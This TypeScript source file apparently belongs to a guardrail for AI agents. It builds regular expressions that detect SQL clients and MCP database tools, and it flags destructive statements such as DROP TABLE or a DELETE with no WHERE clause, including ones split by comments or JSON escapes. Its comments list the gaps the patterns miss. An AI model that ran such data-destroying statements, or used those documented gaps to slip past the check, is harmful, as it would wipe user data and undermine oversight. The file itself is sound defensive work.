export const RUNS_SQL =
  "^(?=[\\s\\S]*\\b(?:psql|pgcli|mysql|mysqlsh|mariadb|mycli|sqlite3|litecli|sqlcmd|sqlplus|usql|clickhouse(?:-client|\\s+client)|cockroach\\s+sql|snowsql|bq\\s+query|cqlsh|duckdb|prisma\\s+db\\s+execute|d1\\s+execute)\\b)[\\s\\S]*";

/**
 * The label of an MCP database tool whose SQL argument `MCP_COMMAND_FIELDS` names, under any
 * server name: the PostgreSQL reference server's `query`, the SQLite reference server's
 * `read_query`, `write_query` and `create_table`, Supabase's `execute_sql` and
 * `apply_migration`, and Neon's `run_sql`.
 *
 * A guardrail whose statement shape also reads as prose (a DELETE or an UPDATE) uses this label
 * rather than `mcp__*`, so a ticket, a chat message or a pull request sent through an MCP tool
 * is not read as SQL. A database server whose tool has another name is not covered.
 */
export const MCP_SQL_TOOLS =
  "mcp__*__{query,read_query,write_query,create_table,execute_sql,apply_migration,run_sql}";

// ── SQL keywords split by line breaks and comments ───────────────────────────

/**
 * The start of a SQL keyword: the start of the text, a non-word character, or one of the JSON
 * escapes `\n` `\r` `\t` `\f`. A database tool's SQL argument normally reaches the engine
 * decoded, with real line breaks; when the engine reads the whole serialized input instead (an
 * input capped through its SQL argument), a line break is the two characters `\n`, and `\b` does
 * not see a word start after the `n`, so the escape is named here.
 */
export const SQL_LB = "(?:^|\\\\[nrtf]|[^\\w])";

/**
 * The blank between `keyword` and the next SQL keyword, in text that may be serialized JSON: any run
 * of whitespace, a JSON `\n` `\r` `\t` `\f` or `\u000b` escape, a `/* … *\/` comment of up to 200
 * characters, or a `--` or `#` comment up to the end of its line (a JSON `\n` or `\r` escape, or a
 * real line feed or carriage return). The comment may hold quotes and backslashes, as a decoded SQL
 * argument does.
 *
 * The run is unbounded and linear. Each piece starts with a different character and a comment ends at
 * its first `*\/`, so the run has one parse; and a comment in the run may not contain `keyword`, so
 * the run that follows one `keyword` never reaches the next one, and no text is read from two of them.
 * A comment that does contain the keyword ends the run there.
 */
export const sqlGapMcpLong = (keyword: string): string =>
  `(?:\\s|\\\\[nrtf]|\\\\u000b|/\\*(?:(?!${keyword})[^*]|\\*(?!/)){0,200}\\*/|(?:--|#)(?:(?!${keyword})[^\\n\\r\\\\]|\\\\[^nr\\n\\r]|\\\\(?=[\\n\\r])){0,200}(?:\\\\[nr]|[\\n\\r]))+`;

/**
 * One blank of {@link sqlGapMcp} without comments, used as `${SQL_GAP_NL}+`, for a pattern with too
 * many gaps to fit the length limit. Each piece is one character or one escape, so a run has one parse.
 */
export const SQL_GAP_NL = "(?:\\s|\\\\[nrtf])";

/**
 * The blank between `keyword` and the next SQL keyword on a shell command line: any run of whitespace,
 * a backslash-newline continuation, a `/* … *\/` comment of up to 200 characters, or a `--` comment up
 * to the end of its line (a line feed or a carriage return). Unbounded and linear, as
 * {@link sqlGapMcp}.
 */
export const sqlGapShLong = (keyword: string): string =>
  `(?:\\s|\\\\\\n|/\\*(?:(?!${keyword})[^*]|\\*(?!/)){0,200}\\*/|--(?:(?!${keyword})[^\\n\\r]){0,200}[\\n\\r])+`;

/**
 * A short gap, up to eight pieces, whose comments may contain any word, the keyword included
 * (`DROP /* drop *\/ TABLE`). Bounded, so it is linear however many comments repeat the keyword.
 */
const SQL_GAP_MCP_SHORT =
  "(?:\\s|\\\\[nrtf]|\\\\u000b|/\\*(?:[^*]|\\*(?!/)){0,200}\\*/|(?:--|#)(?:[^\\n\\r\\\\]|\\\\[^nr\\n\\r]|\\\\(?=[\\n\\r])){0,200}(?:\\\\[nr]|[\\n\\r])){1,8}";
const SQL_GAP_SH_SHORT =
  "(?:\\s|\\\\\\n|/\\*(?:[^*]|\\*(?!/)){0,200}\\*/|--[^\\n\\r]{0,200}[\\n\\r]){1,8}";

/**
 * The two gaps after `keyword`, one pattern each: any length when no comment in it holds the keyword
 * ({@link sqlGapMcpLong}), or up to eight pieces with any comments. A gap that is both longer than
 * eight pieces and holds a comment with the keyword is not read.
 */
export const sqlGapsMcp = (keyword: string): string[] => [
  sqlGapMcpLong(keyword),
  SQL_GAP_MCP_SHORT,
];
export const sqlGapsSh = (keyword: string): string[] => [sqlGapShLong(keyword), SQL_GAP_SH_SHORT];

/**
 * {@link RUNS_SQL} in four parts, each naming some of the SQL clients, for patterns too long to fit
 * the length limit beside the whole list. A command matches one of them when it matches RUNS_SQL.
 */
export const RUNS_SQL_PARTS: readonly string[] = [
  "psql|pgcli|mysql|mysqlsh|mariadb",
  "mycli|sqlite3|litecli|sqlcmd|sqlplus|usql",
  "clickhouse(?:-client|\\s+client)|cockroach\\s+sql|snowsql|bq\\s+query",
  "cqlsh|duckdb|prisma\\s+db\\s+execute|d1\\s+execute",
].map((clients) => `^(?=[\\s\\S]*\\b(?:${clients})\\b)[\\s\\S]*`);

/**
 * No `WHERE` later in the same statement and the same JSON string value, as a lookahead. A JSON
 * escape (`\"`, `\n`) is read as one unit; an unescaped `"` followed by `,`, `}` or `]` ends the
 * string value, so a `WHERE` in another argument does not scope the statement; a `;` ends the
 * statement. A `WHERE` after a JSON `\n` counts. Bounded at 1000 characters, so the scan stays
 * linear; a `WHERE` further away is not seen.
 */
export const NO_WHERE_MCP =
  '(?!(?:[^;"\\\\]|\\\\[\\s\\S]|"(?!\\s{0,4}[,}\\]])){0,1000}?(?:\\\\[nrtf]|[^\\w\\\\])where\\b)';

/**
 * A comment marker before the keyword: `-- ` or `# ` (each with a blank after it) earlier on the same
 * line, or an unclosed `/*` earlier (a block comment spans lines), up to
 * 200 characters back, in an MCP tool's text (not crossing a line break, real or as a JSON `\n` or
 * `\r` escape, or a `"` that ends a JSON string value), or on a shell line up to 99 characters after an open quote (so a shell's own `--`, as in
 * `kubectl exec … -- mysql -e …`, is not a marker). It does not know about quotes, so a marker inside a string or `#`
 * as an operator counts too; that is why it only moves a statement from a block to a hold.
 */
const MARKER_BEFORE_MCP =
  '(?:(?:--\\s|#\\s)(?:[^\\\\"\\n\\r]|\\\\[^nr\\n\\r]){0,200}|/\\*(?:[^*\\\\"]|\\\\[^"]|\\*(?!/)){0,200})';
const MARKER_BEFORE_SH =
  "[\"'][^\"'\\n\\r]{0,99}(?:(?:--\\s|#\\s)[^\"'\\n\\r]{0,200}|/\\*(?:[^*\"']|\\*(?!/)){0,200})";

/**
 * `keyword`, with no comment marker before it on its line. The check is a lookbehind placed after the
 * keyword, so it runs only where the keyword is. A block rule uses this; the same statement after a
 * marker is matched by {@link sqlKeywordAfterMarkerMcp} in a hold rule instead.
 */
export const sqlKeywordOutsideCommentMcp = (keyword: string): string =>
  `${keyword}(?<!${MARKER_BEFORE_MCP}${keyword})`;
export const sqlKeywordOutsideCommentSh = (keyword: string): string =>
  `${keyword}(?<!${MARKER_BEFORE_SH}${keyword})`;

/** `keyword` with a comment marker before it on its line: the complement of the two above. */
export const sqlKeywordAfterMarkerMcp = (keyword: string): string =>
  `${keyword}(?<=${MARKER_BEFORE_MCP}${keyword})`;
export const sqlKeywordAfterMarkerSh = (keyword: string): string =>
  `${keyword}(?<=${MARKER_BEFORE_SH}${keyword})`;

/**
 * `patterns` as conditions of `base`, ten patterns to a condition (the most one condition takes), so a
 * long generated list can be spread over as many conditions as it needs.
 */
export function inConditions(
  base: Omit<MatchCondition, "detail_matches">,
  patterns: readonly string[],
): MatchCondition[] {
  return Array.from({ length: Math.ceil(patterns.length / 10) }, (_, i) => ({
    ...base,
    detail_matches: patterns.slice(i * 10, i * 10 + 10),
  }));
}
